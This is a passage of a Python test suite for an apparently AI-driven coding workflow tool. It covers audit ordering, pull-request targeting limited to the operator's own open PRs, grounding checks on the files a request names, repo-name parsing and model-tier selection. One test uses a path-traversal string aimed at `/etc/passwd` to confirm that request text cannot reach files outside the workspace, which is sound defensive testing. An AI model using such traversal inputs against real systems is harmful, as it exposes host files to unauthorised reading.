    """The audit trail must stay chronological under volume — iter_audit_entries() orders by
    insertion (SQLite `id ASC`), not by the `at` timestamp string, so same-second writes can't
    tie/reorder."""

    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="otto-audit-")
        self._orig_db = engine._DB
        engine._DB = os.path.join(self.dir, "otto.db")
        self.cap = registry.Capability("skill", "order-test", "d")
        self.cap.risk = "read"

    def tearDown(self):
        engine._DB = self._orig_db
        shutil.rmtree(self.dir, ignore_errors=True)

    def test_many_entries_stay_in_insertion_order(self):
        for i in range(50):
            engine._audit(f"wf-{i:04d}", f"request {i}", self.cap, f"result {i}", 0)
        entries = list(engine.iter_audit_entries())
        self.assertEqual(len(entries), 50)
        ids = [e["workflow"] for e in entries]
        self.assertEqual(ids, sorted(ids), "entries must stay in insertion order")
        self.assertEqual(ids[-1], "wf-0049")


class PrTargetTests(unittest.TestCase):
    """A fresh request naming an OPEN pull request must branch off THAT PR's head, not the
    default branch (`web-d2438694`: the request described `hf download` at line ~148 of a file
    whose default-branch copy is 82 lines long, so no attempt could reach the code and the run
    shipped a change to the wrong revision as a second PR against the wrong base)."""

    def setUp(self):
        import intents
        self._orig_works_on = intents.works_on_pr
        intents.works_on_pr = lambda request, num: True

    def tearDown(self):
        import intents
        intents.works_on_pr = self._orig_works_on

    def test_an_owned_pr_the_task_does_not_work_ON_is_never_a_target(self):
        """`web-bce4211b`: "Close ... #759 once this lands" checked #759 out, and `web-eaa3d9ec`:
        "Ignore open vllm PRs #21, #46" worked on #46 — owned and open, but not the task."""
        import intents
        asked = []

        def fake_run(args, **kw):
            if args[:3] == ["gh", "api", "user"]:
                return (0, "me", "")
            return (0, '{"state":"OPEN","url":"u","headRefName":"feat",'
                       '"isCrossRepository":false,"author":{"login":"me"}}', "")
        intents.works_on_pr = lambda request, num: asked.append(num) or num == 8
        orig_run, orig_resolve = workspace._run, workspace.resolve
        workspace._run = fake_run
        workspace.resolve = lambda r: {"name": "infra", "path": "/x",
                                       "origin": "https://github.com/acme/infra.git"}
        try:
            self.assertIsNone(workspace.pr_target("infra", "build it; close acme/infra#7 after"))
            self.assertEqual(asked, [7])
            got = workspace.pr_target("infra", "ignore acme/infra#7, finish acme/infra#8")
            self.assertEqual(got["number"], 8)
        finally:
            workspace._run, workspace.resolve = orig_run, orig_resolve

    def test_works_on_pr_needs_a_UNANIMOUS_on(self):
        """A wrong target pushes into a PR the task never asked to touch; a missed one is the
        fresh-branch behaviour that predates `pr_target`. So one dissent is NOT."""
        import intents
        intents.works_on_pr = self._orig_works_on
        orig = intents.gateway.complete
        for replies, want in ((["ON", "ON", "ON"], True), (["ON", "NOT", "ON"], False),
                              (["NOT"] * 3, False), (["", "", ""], False)):
            it = iter(replies)
            intents.gateway.complete = lambda tier, prompt, **k: next(it)
            try:
                self.assertIs(intents.works_on_pr("finish #8", 8), want, replies)
            finally:
                intents.gateway.complete = orig

    def test_a_failing_classifier_means_no_target_not_a_dead_run(self):
        """`gateway.complete` raises on a tier error or a strict-mode stop; `pr_target` is
        best-effort, so that must read as NOT rather than fail `resolve_pr_target`."""
        import intents
        intents.works_on_pr = self._orig_works_on
        orig = intents.gateway.complete

        def boom(tier, prompt, **k):
            raise RuntimeError("claude tier call failed")
        intents.gateway.complete = boom
        try:
            self.assertIs(intents.works_on_pr("finish #8", 8), False)
        finally:
            intents.gateway.complete = orig

    def test_refs_are_extracted_from_every_shape(self):
        slug = "acme/infra"
        f = workspace.request_pr_refs
        self.assertEqual(f("fix acme/infra#498 please", slug=slug), [(slug, 498)])
        self.assertEqual(f("see https://github.com/acme/infra/pull/12", slug=slug), [(slug, 12)])
        self.assertEqual(f("work on #429", slug=slug), [(None, 429)])

    def test_a_bare_repo_name_ref_is_recognised(self):
        """`web-3b6f2613` wrote "(ci#106)" and NEITHER other pattern matched: the slug form
        wants an owner, and there `#` follows `y`, not a space. The run got a default-branch
        clone for code that lives only on that PR."""
        slug = "acme/ci"
        f = workspace.request_pr_refs
        self.assertEqual(f("fix settings.kts (ci#106) please", slug=slug), [(slug, 106)])
        self.assertEqual(f("ci#106", slug=slug), [(slug, 106)])

    def test_a_bare_name_that_is_not_this_repo_is_ignored(self):
        """Unbounded, `word#123` matches anything — which is how an unrelated number becomes a
        branch switch."""
        self.assertEqual(workspace.request_pr_refs("ticket abc#12", slug="acme/ci"), [])
        self.assertEqual(workspace.request_pr_refs("platform#12", slug="acme/ci"), [])

    def test_a_pr_in_another_repo_is_never_a_target(self):
        """The clone is provisioned against ONE repo; a reference to someone else's PR must not
        steer it. Same containment `pr_branch` applies to a URL."""
        self.assertEqual(workspace.request_pr_refs("see other/repo#12", slug="acme/infra"), [])
        self.assertEqual(
            workspace.request_pr_refs("https://github.com/other/repo/pull/12", slug="acme/infra"),
            [])

    def test_a_qualified_ref_is_not_also_counted_as_a_bare_one(self):
        self.assertEqual(workspace.request_pr_refs("acme/infra#498", slug="acme/infra"),
                         [("acme/infra", 498)])

    def test_only_an_OPEN_same_repo_pr_becomes_a_target(self):
        """OPEN is the whole discriminator. A merged PR ("revert #498", "fix the bug #498
        introduced") must fall through to a fresh branch off the default, and an issue number
        must too — `gh pr view` is what tells them apart, not the wording."""
        seen = []

        def fake_run(args, **kw):
            seen.append(args)
            num = args[3]
            if args[:3] == ["gh", "api", "user"]:
                return (0, "me", "")
            A = '"author":{"login":"me"}'
            body = {"7": '{"state":"OPEN","url":"u/7","headRefName":"feat","isCrossRepository":false,%s}' % A,
                    "8": '{"state":"MERGED","url":"u/8","headRefName":"old","isCrossRepository":false,%s}' % A,
                    "9": '{"state":"OPEN","url":"u/9","headRefName":"fork","isCrossRepository":true,%s}' % A}
            return (0, body[num], "") if num in body else (1, "", "no such pr")

        orig_run, orig_resolve = workspace._run, workspace.resolve
        workspace._run = fake_run
        workspace.resolve = lambda r: {"name": "infra", "path": "/x",
                                       "origin": "https://github.com/acme/infra.git"}
        try:
            self.assertEqual(workspace.pr_target("infra", "do acme/infra#7")["branch"], "feat")
            self.assertIsNone(workspace.pr_target("infra", "revert acme/infra#8"))
            self.assertIsNone(workspace.pr_target("infra", "issue acme/infra#404"))
            # A fork's head branch does not exist on our origin, so from_branch could not fetch it.
            self.assertIsNone(workspace.pr_target("infra", "do acme/infra#9"))
        finally:
            workspace._run, workspace.resolve = orig_run, orig_resolve

    def test_a_pr_named_only_in_the_CARRIED_conversation_is_never_a_target(self):
        """#154 (`web-739eb303`): "work on issue infra#665" carried the earlier thread, which
        named PR #668, and #668 took over the task. Only the task above the carry may name one."""
        import contracts
        probed = []

        def fake_run(args, **kw):
            if args[:3] == ["gh", "api", "user"]:
                return (0, "me", "")
            probed.append(args[3])
            if args[3] == "665":
                return (1, "", "not a pull request")      # an issue
            return (0, '{"state":"OPEN","url":"u","headRefName":"feat",'
                       '"isCrossRepository":false,"author":{"login":"me"}}', "")
        carried = contracts.CARRIED_CONTEXT_MARK + "\nearlier: I opened acme/infra#668"
        orig_run, orig_resolve = workspace._run, workspace.resolve
        workspace._run = fake_run
        workspace.resolve = lambda r: {"name": "infra", "path": "/x",
                                       "origin": "https://github.com/acme/infra.git"}
        try:
            self.assertIsNone(workspace.pr_target("infra", "work on issue infra#665" + carried))
            self.assertNotIn("668", probed)
            self.assertEqual(workspace.pr_target("infra", "fix acme/infra#7" + carried)["number"], 7)
        finally:
            workspace._run, workspace.resolve = orig_run, orig_resolve

    def test_only_the_operators_OWN_pr_is_a_target(self):
        """Merely NAMING a PR is weak evidence of intent ("add a test like the one in #480"),
        and acting on it against a colleague's branch pushes commits into their review — worse
        than the wrong-base PR this feature prevents. Fails closed on an unknown viewer."""
        def gh(author, viewer):
            def fake_run(args, **kw):
                if args[:3] == ["gh", "api", "user"]:
                    return (0, viewer, "") if viewer else (1, "", "no auth")
                return (0, '{"state":"OPEN","url":"u","headRefName":"feat",'
                           '"isCrossRepository":false,"author":{"login":"%s"}}' % author, "")
            return fake_run

        orig_run, orig_resolve = workspace._run, workspace.resolve
        workspace.resolve = lambda r: {"name": "infra", "path": "/x",
                                       "origin": "https://github.com/acme/infra.git"}
        try:
            workspace._run = gh("me", "me")
            self.assertEqual(workspace.pr_target("infra", "do acme/infra#7")["branch"], "feat")
            workspace._run = gh("a-colleague", "me")
            self.assertIsNone(workspace.pr_target("infra", "like acme/infra#7"))
            workspace._run = gh("me", None)
            self.assertIsNone(workspace.pr_target("infra", "do acme/infra#7"))
        finally:
            workspace._run, workspace.resolve = orig_run, orig_resolve

    def test_probes_are_bounded(self):
        """A request quoting an issue thread full of `#N` must not turn one provision into dozens
        of network round-trips."""
        calls = []
        orig_run, orig_resolve = workspace._run, workspace.resolve
        workspace._run = lambda args, **kw: (calls.append(args), (1, "", ""))[1]
        workspace.resolve = lambda r: {"name": "infra", "path": "/x",
                                       "origin": "https://github.com/acme/infra.git"}
        try:
            workspace.pr_target("infra", " ".join(f"#{n}" for n in range(100, 140)))
        finally:
            workspace._run, workspace.resolve = orig_run, orig_resolve
        self.assertLessEqual(len(calls), 3, "pr_target must bound how many refs it probes")

    def test_the_fresh_provision_call_site_uses_the_target(self):
        """Every other piece of this is dead code if the fresh repo-mode provision still hardcodes
        a default-branch clone."""
        src = workflow_src()
        i = src.index("provision_workspace,\n                {\"repo\": repo, \"run_id\": workflow.info().workflow_id,")
        block = src[i:i + 400]
        self.assertIn('"from_branch": bool(target)', block)
        self.assertIn('"branch": target', block)
        # The target itself is resolved once, above the gate, because the plan preview needs it.
        self.assertIn("target = self._pr_target.get(\"branch\")", src)

    def test_finalize_amends_the_targeted_pr_instead_of_opening_a_second(self):
        """Branching off an open PR and then running `gh pr create` anyway would produce exactly
        the duplicate-PR outcome this feature exists to prevent."""
        src = workflow_src()
        # Anchored on the call, not its indentation — the payload is what matters, and
        # pinning leading spaces re-breaks this on any extraction that moves the block.
        i = re.search(r"finalize_workspace,\s*\{\"run_id\": workflow\.info\(\)\.workflow_id", src)
        self.assertIsNotNone(i, "the finalize_workspace call site moved or changed shape")
        payload = src[i.start():i.start() + 1400]
        self.assertIn('"existing_pr": bool(self._pr_target.get("branch"))', payload)
        self.assertIn('"branch": self._pr_target.get("branch")', payload)

    def test_a_retry_is_told_it_is_continuing_the_tickets_pr(self):
        """A tree full of earlier work reads as a stale branch unless the run is told otherwise."""
        src = workflow_src()
        self.assertIn('"issue": params.get("reply_to")', src)
        self.assertIn('request += RETRY_NOTE.format(number=self._pr_target.get("number"))', src)
        self.assertLess(src.index("request += RETRY_NOTE"), src.index("await self._take_fast_lane("))
        self.assertLess(src.index("request = strip_retry_note(request)"),
                        src.index("request += RETRY_NOTE"))

    def test_a_retried_request_drops_the_note_it_was_audited_with(self):
        from wf_repo import RETRY_NOTE, strip_retry_note
        once = "fix the board" + RETRY_NOTE.format(number=7)
        self.assertEqual(strip_retry_note(once), "fix the board")
        self.assertEqual(strip_retry_note(once + RETRY_NOTE.format(number=12)), "fix the board")
        self.assertEqual(strip_retry_note("This is a retry of this ticket."),
                         "This is a retry of this ticket.")

    def test_the_result_says_it_updated_a_pr_rather_than_opened_one(self):
        """Reporting "opened draft PR" after pushing to someone else's branch names a PR that
        does not exist, and hides the one decision the reader most needs to see."""
        src = workflow_src()
        self.assertIn("**Updated PR #", src)
        i = src.index("**Updated PR #")
        self.assertIn("self._pr_target['branch']", src[i:i + 400])


class PostPrLoopSpecTests(unittest.TestCase):
    """The review and QA loops are one body driven by `wf_postpr._LOOPS` (issue #58), so a typo in
    a spec is a silent wrong answer rather than a crash: `setattr(self, spec["attr"], …)` on a name
    `OttoWorkflow.__init__` never declared just grows a new attribute, `status()` keeps reading the
    real one, and the Board card sits on "running" for the whole loop. Nothing else can see that —
    the loops need a Temporal worker to run at all."""

    def test_every_spec_names_state_the_workflow_actually_declares(self):
        import wf_postpr, workflows
        wf = workflows.OttoWorkflow()
        for kind, spec in wf_postpr._LOOPS.items():
            self.assertTrue(hasattr(wf, spec["attr"]),
                            f"{kind} writes its state to self.{spec['attr']}, which "
                            "OttoWorkflow.__init__ never declares — status() cannot see it")

    def test_no_two_specs_share_a_wid_suffix_or_a_state_attribute(self):
        """Both loops run in the SAME workflow, one after the other. A shared wid makes the second
        round's audit rows collide with the first's; a shared attr makes one loop's progress
        overwrite the other's on the card."""
        import wf_postpr
        for field in ("attr", "wid", "fix_wid", "cap_field", "source"):
            vals = [spec[field] for spec in wf_postpr._LOOPS.values()]
            self.assertEqual(len(set(vals)), len(vals), f"two loops share a {field}: {vals}")

    def test_the_audit_trails_wid_pattern_still_matches_what_the_loops_mint(self):
        """`audit._POST_PR_WID` is a hand-written mirror of these suffixes — it is how the 49
        historical rounds that predate `verdict_source` are recognised at all. A spec renaming
        its suffix leaves the pattern reading a shape nothing mints, and the drift is invisible:
        the scorecard just goes back to pricing those rounds as capability failures."""
        import audit, wf_postpr
        for kind, spec in wf_postpr._LOOPS.items():
            self.assertRegex(f"web-abc1234-{spec['wid']}0", audit._POST_PR_WID,
                             f"{kind}'s round wid is not what the audit trail looks for")
            # ...and a FIX round must NOT match: it records `verdict: None` and is a run of the
            # write capability, not a judgement about the PR.
            self.assertIsNone(audit._POST_PR_WID.search(f"web-abc1234-{spec['fix_wid']}0"),
                              f"{kind}'s fix-round wid reads as a judging round")


class GroundingTests(unittest.TestCase):
    """Does the tree the run was handed actually contain the thing the request is about? Nothing
    in Otto asked this before: all four judges scored "does the output satisfy the request"
    against whatever tree the run held, so a well-executed change to the wrong file passed."""

    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="otto-ground-")
        os.makedirs(os.path.join(self.d, "runbooks", "vllm"))
        self.f = os.path.join(self.d, "runbooks", "vllm", "upload-weights.sh")
        with open(self.f, "w") as fh:
            fh.write("\n".join(f"line {i}" for i in range(82)))

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def test_a_line_number_the_file_cannot_have_is_reported(self):
        """The real case: "line ~148" against an 82-line copy of the named file."""
        notes = workspace.grounding(
            self.d, "fix `runbooks/vllm/upload-weights.sh` at line ~148 to pin ${SHA}")
        self.assertTrue(notes)
        self.assertIn("148", notes[0])
        self.assertIn("82", notes[0])

    def test_a_path_named_only_in_the_CARRIED_conversation_is_not_a_claim(self):
        """#154: the carry is an earlier conversation, not a claim about THIS tree."""
        import contracts
        req = ("tidy the README" + contracts.CARRIED_CONTEXT_MARK
               + "\nearlier: see runbooks/vllm/missing.sh at line ~148")
        self.assertEqual(workspace.grounding(self.d, req), [])

    def test_a_line_attached_to_the_path_is_read(self):
        """`path:line` is how this repo's own conventions write it, and the free-floating
        "line ~N" regex did not match it — so `settings.kts:1437-1441` against a 1100-line file
        produced no note at all (`web-3b6f2613`)."""
        notes = workspace.grounding(
            self.d, "fix runbooks/vllm/upload-weights.sh:900-905 where the retry is wrong")
        self.assertTrue(notes)
        self.assertIn("900", notes[0])

    def test_an_attached_line_beats_a_free_floating_one(self):
        """A "line N" elsewhere in the text may be about a different file; the attached number
        is bound to this one."""
        notes = workspace.grounding(
            self.d, "port the fix from line 5 into runbooks/vllm/upload-weights.sh:900")
        self.assertTrue(notes)
        self.assertIn("900", notes[0])

    def test_a_plausible_line_number_is_not_reported(self):
        """Ordinary imprecision ("~75" in an 82-line file) must stay silent — a false mismatch
        tells a run its own request is wrong, which is worse than saying nothing."""
        self.assertEqual(
            workspace.grounding(self.d, "fix `runbooks/vllm/upload-weights.sh` at line 75"), [])

    def test_a_named_file_that_does_not_exist_is_reported(self):
        notes = workspace.grounding(self.d, "update `runbooks/vllm/nope.sh` please")
        self.assertTrue(notes)
        self.assertIn("nope.sh", notes[0])

    def test_a_request_that_matches_the_tree_is_silent(self):
        self.assertEqual(
            workspace.grounding(self.d, "update `runbooks/vllm/upload-weights.sh` please"), [])

    def test_a_url_in_the_request_is_not_read_as_a_repo_path(self):
        """`https://github.com/acme/infra/blob/main/setup.py` parses as a path and would be
        reported missing — telling the run its own request is ungrounded, which is worse than
        silence. Bare hostnames (`example.com/a/b.html`) are the same shape."""
        self.assertEqual(
            workspace.grounding(self.d, "see https://github.com/acme/infra/blob/main/setup.py"), [])
        self.assertEqual(workspace.grounding(self.d, "docs at example.com/a/b.html"), [])

    def test_request_text_can_never_escape_the_workspace(self):
        """A path out of the request reaching `open()` unchecked would let request text probe the
        host filesystem through the mismatch note."""
        self.assertEqual(workspace.grounding(self.d, "read `../../etc/passwd.txt`"), [])

    def test_the_note_tells_the_run_to_report_rather_than_substitute(self):
        note = judging._grounding_note(["the request points at line 148 of `x.sh`"])
        self.assertIn("148", note)
        low = note.lower()
        self.assertIn("say so", low)
        # The two moves that actually happened on web-d2438694, both forbidden by name.
        self.assertIn("do not go looking", low)
        self.assertIn("outside your working directory", low)

    def test_no_mismatch_means_no_note(self):
        self.assertIsNone(judging._grounding_note([]))
        self.assertIsNone(judging._grounding_note(None))

    def test_the_judge_is_told_which_way_each_verdict_goes(self):
        """Reporting the mismatch must PASS and silently substituting must FAIL — a rule that
        only said "there is a mismatch" would push the judge to fail the honest answer."""
        seen = {}

        def fake_confirm(task, prompt, parse, adverse, **_):
            seen["prompt"] = prompt
            return {"passed": True, "critique": ""}

        orig = judging.confirm_adverse
        judging.confirm_adverse = fake_confirm
        try:
            judging.verify("req", _cap_stub(), "out",
                           grounding=["the request names `x.sh`, which does not exist"])
        finally:
            judging.confirm_adverse = orig
        p = seen["prompt"]
        self.assertIn("x.sh", p)
        self.assertIn("PASSES on this point if it reports the mismatch", p)
        self.assertIn("FAILS if the output silently edited something else", p)

    def test_a_clean_run_pays_nothing(self):
        seen = {}

        def fake_confirm(task, prompt, parse, adverse, **_):
            seen["prompt"] = prompt
            return {"passed": True, "critique": ""}

        orig = judging.confirm_adverse
        judging.confirm_adverse = fake_confirm
        try:
            judging.verify("req", _cap_stub(), "out", grounding=[])
        finally:
            judging.confirm_adverse = orig
        self.assertNotIn("contradictions", seen["prompt"])

    def test_the_note_and_the_judge_rule_are_both_threaded_from_the_workflow(self):
        """Computed and then dropped on the floor is the classic shape of this bug."""
        src = workflow_src()
        self.assertEqual(src.count('"grounding": self._grounding'), 4,
                         "grounding must reach run_capability, verify_capability, the "
                         "resumed-turn run_capability AND the brainstorm turn — a resume is the "
                         "path most likely to be sitting on a stale branch, and a brainstorm "
                         "that reasons about a file the tree doesn't have is worse than a task "
                         "that does: nothing downstream judges it")
        acts = open("activities.py").read()
        self.assertIn('grounding=payload.get("grounding")', acts)
        self.assertEqual(acts.count('grounding=payload.get("grounding")'), 2)


class RepoNameBoundaryTests(unittest.TestCase):
    """`candidate_repo` decides repo-mode for the general worker with no LLM in the loop, so a
    mis-read here silently disables isolation. Underscore had to join the boundary class: this
    codebase is full of `infra_*` / `webapp_*` identifiers."""

    NAMES = ["aws-cost-report", "webapp", "infra", "ci", "productivity-tracker"]

    def test_an_identifier_is_not_a_repo_mention(self):
        """`web-09c964f7`: "the infra_stop_weights_agent build in ... (ci#106)" named TWO
        repos, went ambiguous, returned None — so a write run got no clone, and with every
        registered checkout write-denied it had nowhere to work at all."""
        r = "fix the infra_stop_weights_agent build in acme-corp/ci PR #106"
        self.assertEqual(intents.candidate_repo(r, self.NAMES), "ci")

    def test_a_real_mention_still_matches(self):
        self.assertEqual(intents.candidate_repo("fix a bug in ci", self.NAMES), "ci")

    def test_two_real_repos_are_still_ambiguous(self):
        self.assertIsNone(intents.candidate_repo("sync ci and webapp", self.NAMES))

    def test_the_boundary_is_shared_by_both_passes(self):
        """The leading-segment pass had the same class — it must not regress separately."""
        self.assertIsNone(intents.candidate_repo("see productivity_tracker_v2 notes", ["webapp"]))

    def test_a_claimed_unregistered_repo_is_ambiguous(self):
        """`web-83c9fd12`: "the infra/billing repository" cloned `infra` (billing unregistered), so
        the worker found no manifests and told the user to relaunch."""
        for r in ("open a PR in the infra/billing repository that sets maxUnavailable",
                  "open a PR in the `billing` repo, mirroring infra"):
            self.assertIsNone(intents.candidate_repo(r, self.NAMES), r)
        self.assertEqual(intents.candidate_repo("open a PR in the infra/billing repository",
                                                self.NAMES + ["billing"]), None)

    def test_a_generic_repo_phrase_is_not_a_claim(self):
        """A false claim returns None -> no clone, nowhere to write, so only explicit shapes
        count: prepositions ("in repo infra"), adjectives ("the helm repo") and an org/repo
        slash with the registered name in the repo slot must keep auto-engaging."""
        for r in ("fix the bug in the infra repo", "update this repository's infra docs",
                  "fix infra repository drift", "fix the bug in repo infra",
                  "open a PR to repo infra", "bump the infra's terraform repo",
                  "update every repo in infra", "fix a bug in the acme-corp/infra repository"):
            self.assertEqual(intents.candidate_repo(r, self.NAMES), "infra", r)


class PreviewModelTierTests(unittest.TestCase):
    """"Which model writes the plan I approve" was not a setting — the preview took the EXECUTION
    model, so an operator who set the "plan" tier to Opus got a stronger swarm decomposer and a
    preview that never read it. With execution on a LOCAL model it fell through to
    `_default_claude` (deliberately the CHEAPEST tier) and the gate showed a Haiku-written plan."""

    def _cfg(self, execution, preview=None):
        cfg = {"pool": [{"name": "claude-opus", "provider": "claude", "model": "claude-opus-4-8"},
                        {"name": "claude-sonnet", "provider": "claude", "model": "claude-sonnet-5"},
                        {"name": "claude-haiku", "provider": "claude",
                         "model": "claude-haiku-4-5-20251001"},
                        {"name": "ds", "provider": "openai", "model": "deepseek-v4-flash"}],
               "assign": {"execution": execution, "preview": preview or "claude-sonnet"}}
        return cfg

    def test_the_preview_tier_is_what_decides(self):
        self.assertEqual(
            gateway.preview_model_id(self._cfg("ds", preview="claude-opus")), "claude-opus-4-8")

    def test_it_does_not_follow_the_execution_assignment(self):
        """The bug: setting execution changed which model wrote the plan, as a side effect."""
        self.assertEqual(
            gateway.preview_model_id(self._cfg("claude-haiku", preview="claude-opus")),
            "claude-opus-4-8")

    def test_preview_model_id_is_the_CLAUDE_half_and_still_degrades(self):
        """`preview_model_id` feeds the `claude -p` dispatch only, exactly like `exec_model_id`:
        a non-Claude assignment does not resolve there. Which BACKEND runs is
        `preview_model_entry`'s answer, and it hands back the real pick."""
        self.assertEqual(gateway.preview_model_id(self._cfg("ds", preview="ds")),
                         "claude-sonnet-5")
        self.assertEqual(gateway.preview_model_entry(self._cfg("ds", preview="ds"))["name"], "ds")

    def test_no_fallback_ever_lands_on_haiku(self):
        """Two mistakes bracket this: 'first pool entry' meant OPUS by default (every run on a
        local model silently billed as opus), and correcting it to CHEAPEST made haiku the silent
        answer everywhere a local model couldn't serve — including the preview, which has no
        verify ladder above it to escalate a weak result."""
        self.assertEqual(gateway._default_claude(self._cfg("ds")), "claude-sonnet-5")
        self.assertEqual(gateway.preview_model_id(self._cfg("ds", preview="ds")),
                         "claude-sonnet-5")

    def test_the_soft_budget_downshift_is_NOT_a_fallback(self):
        """`downshift_model_id` is a deliberate spend lever a run opts into by crossing its soft
        budget, not a silent substitution — cheapest is its whole purpose, so it keeps haiku."""
        self.assertEqual(gateway.downshift_model_id(self._cfg("ds")),
                         "claude-haiku-4-5-20251001")

    def test_preview_is_a_real_tier_and_backfills(self):
        self.assertIn("preview", gateway.TASKS)
        self.assertIn("plan", gateway.TASKS)     # the swarm planner keeps its own tier

    def test_plan_preview_reads_the_preview_tier(self):
        src = open("plans.py").read()
        self.assertIn("gateway.preview_model_id()", src)
        self.assertIn("gateway.preview_model_entry()", src)
        self.assertNotIn("gateway.exec_model_id(cap.name), None", src)

    def test_the_store_now_KEEPS_a_local_preview_assignment(self):
        """`_normalize` used to repoint this, because the substitution was invisible: sonnet ran
        while the store, `/api/models` and the Admin radio all went on naming the local model
        (user-observed — every plan sonnet-shaped with qwen ticked). The repoint was the right
        answer to a preview that could not run locally; with `plans._local_preview` it would now
        silently overwrite a working setting. The pick is kept and dispatched on transport."""
        cfg = gateway._normalize({"pool": self._cfg("ds")["pool"],
                                  "assign": {**{t: "claude-sonnet" for t in gateway.TASKS},
                                             "preview": "ds"}})
        self.assertEqual(cfg["assign"]["preview"], "ds")
        self.assertEqual(gateway.preview_model_entry(cfg)["provider"], "openai")

    def test_a_HOSTED_pick_is_kept_too_and_is_not_called_local(self):
        """Issue #18's open question was answered "Claude-only by transport" and both classes
        were repointed. Plan mode is Otto's now, so both are KEPT — and the class distinction
        still matters in the copy: a hosted frontier model must never be described as local."""
        pool = self._cfg("ds")["pool"] + [{"name": "gpt", "provider": "openai", "model": "gpt-6",
                                           "endpoint": "openai"}]
        cfg = gateway._normalize({"pool": pool,
                                  "endpoints": [{"name": "openai", "kind": "hosted",
                                                 "base_url": "https://api.openai.com/v1"}],
                                  "assign": {**{t: "claude-sonnet" for t in gateway.TASKS},
                                             "preview": "gpt"}})
        self.assertEqual(gateway.model_kind(next(m for m in cfg["pool"] if m["name"] == "gpt")),
                         "hosted")
        self.assertEqual(cfg["assign"]["preview"], "gpt")
        ui = ui_src()
        i = ui.index("const radio=(p,phase)=>")
        block = ui[i:i + 2400]
        j = block.index('phase==="preview"')
        title = block[j:block.index("}", j)]
        self.assertNotIn("no local model", title)

    def test_an_explicit_claude_preview_pick_is_left_alone(self):
        """Normalization must not touch an assignment that runs."""
        cfg = gateway._normalize({"pool": self._cfg("ds")["pool"],
                                  "assign": {**{t: "claude-sonnet" for t in gateway.TASKS},
                                             "preview": "claude-opus"}})
        self.assertEqual(cfg["assign"]["preview"], "claude-opus")

    def test_the_admin_radio_is_tickable_but_WARNS(self):
        """The radio was disabled while a pick could not run. It runs now, so the control opens —
        but the phase still has no verify rung above it and its output is what a human approves,
        which the tooltip has to say or the pick reads as free."""
        ui = ui_src()
        i = ui.index("const radio=(p,phase)=>")
        block = ui[i:i + 2400]
        self.assertIn('phase==="preview"', block)
        self.assertNotIn("disabled'", block)
        j = block.index('phase==="preview"')
        title = block[j:block.index("memory_gc", j)].lower()
        self.assertIn("no retry ladder", title)
        self.assertIn("approve", title)

    def test_the_gate_is_told_who_wrote_the_plan(self):
        """Approving a plan without being told its author is how the downgrade went unnoticed."""
        self.assertIn('"model": preview.get("model")', open("activities.py").read())
        self.assertIn('"plan_model": self._plan_model', workflow_src())
        # server._wf_state's gate block is a WHITELIST — absent here, the browser never sees it.
        self.assertIn('"plan_model": st.get("plan_model")', server_src())
        ui = ui_src()
        self.assertIn("written by", ui)



class RepoUrlRegistrationTests(unittest.TestCase):
    """Registering a project repo by its REMOTE URL (the local checkout is optional).

    A repo is identified by its URL; everything downstream of registration still needs a
    directory, so `registry.project_path` resolves one — the operator's checkout when they
    registered it, Otto's managed clone (`data/repos/<slug>`) otherwise. Every consumer
    (`project_skills`, `conventions`, `file_safety`, `workspace`) reads that effective path
    and needed no change, which is exactly what these tests pin.

    No network: the clone is exercised against a LOCAL git repo used as the remote, so the
    `git clone` path is really run rather than stubbed out.
    """

    def setUp(self):
        self._o_proj = registry.PROJECTS_FILE
        self._o_data = config.DATA_DIR
        self._o_managed = repos.MANAGED
        self._d = tempfile.mkdtemp(prefix="otto-repourl-")
        self.addCleanup(shutil.rmtree, self._d, True)
        config.DATA_DIR = self._d
        repos.MANAGED = os.path.join(self._d, "repos")
        registry.PROJECTS_FILE = os.path.join(self._d, "projects.json")

    def tearDown(self):
        registry.PROJECTS_FILE = self._o_proj
        config.DATA_DIR = self._o_data
        repos.MANAGED = self._o_managed

    def _origin(self, name="widget"):
        """A real git repo on disk, used as the remote a managed clone is cut from."""
        src = os.path.join(self._d, "origin", name)
        os.makedirs(os.path.join(src, ".claude", "skills", "poke"))
        with open(os.path.join(src, ".claude", "skills", "poke", "SKILL.md"), "w") as f:
            f.write("---\nname: poke\ndescription: pokes things\n---\nbody\n")
        with open(os.path.join(src, "CLAUDE.md"), "w") as f:
            f.write("# rules\n- never poke prod\n")
        for args in (["init", "-q", "-b", "main"], ["add", "-A"],
                     ["-c", "user.email=t@t", "-c", "user.name=t", "commit", "-qm", "init"]):
            subprocess.run(["git", "-C", src, *args], check=True, capture_output=True)
        return src

    # --- URL parsing / identity ------------------------------------------------------------

    def test_ssh_and_https_spellings_normalize_to_one_identity(self):
        """Two spellings of one repo must not register as two rows — the whole point of making
        the URL the identity. `git@` and a `.git`-less https URL both mean the same repo."""
        a = repos.parse("git@github.com:owner/repo.git")
        b = repos.parse("https://github.com/owner/repo")
        self.assertEqual(a["url"], b["url"])
        self.assertEqual(a["url"], "https://github.com/owner/repo.git")
        self.assertEqual(a["slug"], "repo")

    def test_non_urls_and_owner_less_urls_are_refused(self):
        for bad in ("", "notaurl", "/home/me/repositories/infra", "https://github.com/owner"):
            self.assertIsNone(repos.parse(bad), bad)

    def test_managed_slug_leads_with_the_repo_name(self):
        """`project_namespace` and the `<repo>:<cap>` catalogue prefix are both the path
        basename, so an `owner--name` directory would silently rename every project capability
        and orphan that project's memory namespace."""
        p = repos.managed_path("https://gitlab.com/group/sub/thing.git")
        self.assertEqual(os.path.basename(p), "thing")
        self.assertEqual(registry.project_namespace(p), "thing")

    def test_managed_path_touches_neither_disk_nor_subprocess(self):
        """`registry.projects()` resolves through this, and `file_safety` calls `projects()` on
        EVERY `claude -p` invocation — a `git remote get-url` in here is a subprocess per repo
        per run. Also why the path must resolve the same before and after the clone lands."""
        calls = []
        orig = repos._run
        repos._run = lambda *a, **k: (calls.append(a) or (0, "", ""))
        self.addCleanup(setattr, repos, "_run", orig)
        before = repos.managed_path("https://github.com/o/widget.git")
        os.makedirs(os.path.join(repos.MANAGED, "widget", ".git"))
        self.assertEqual(repos.managed_path("https://github.com/o/widget.git"), before)
        self.assertEqual(calls, [])

    def test_a_name_collision_from_another_owner_is_refused_not_adopted(self):
        """Handing back the existing `infra` for someone else's `infra` would be undetectable
        downstream: the capability prefix and the memory namespace are both that basename."""
        path = os.path.join(repos.MANAGED, "widget")
        os.makedirs(os.path.join(path, ".git"))
        orig = repos.origin_of
        repos.origin_of = lambda p: "https://github.com/SOMEONE-ELSE/widget.git"
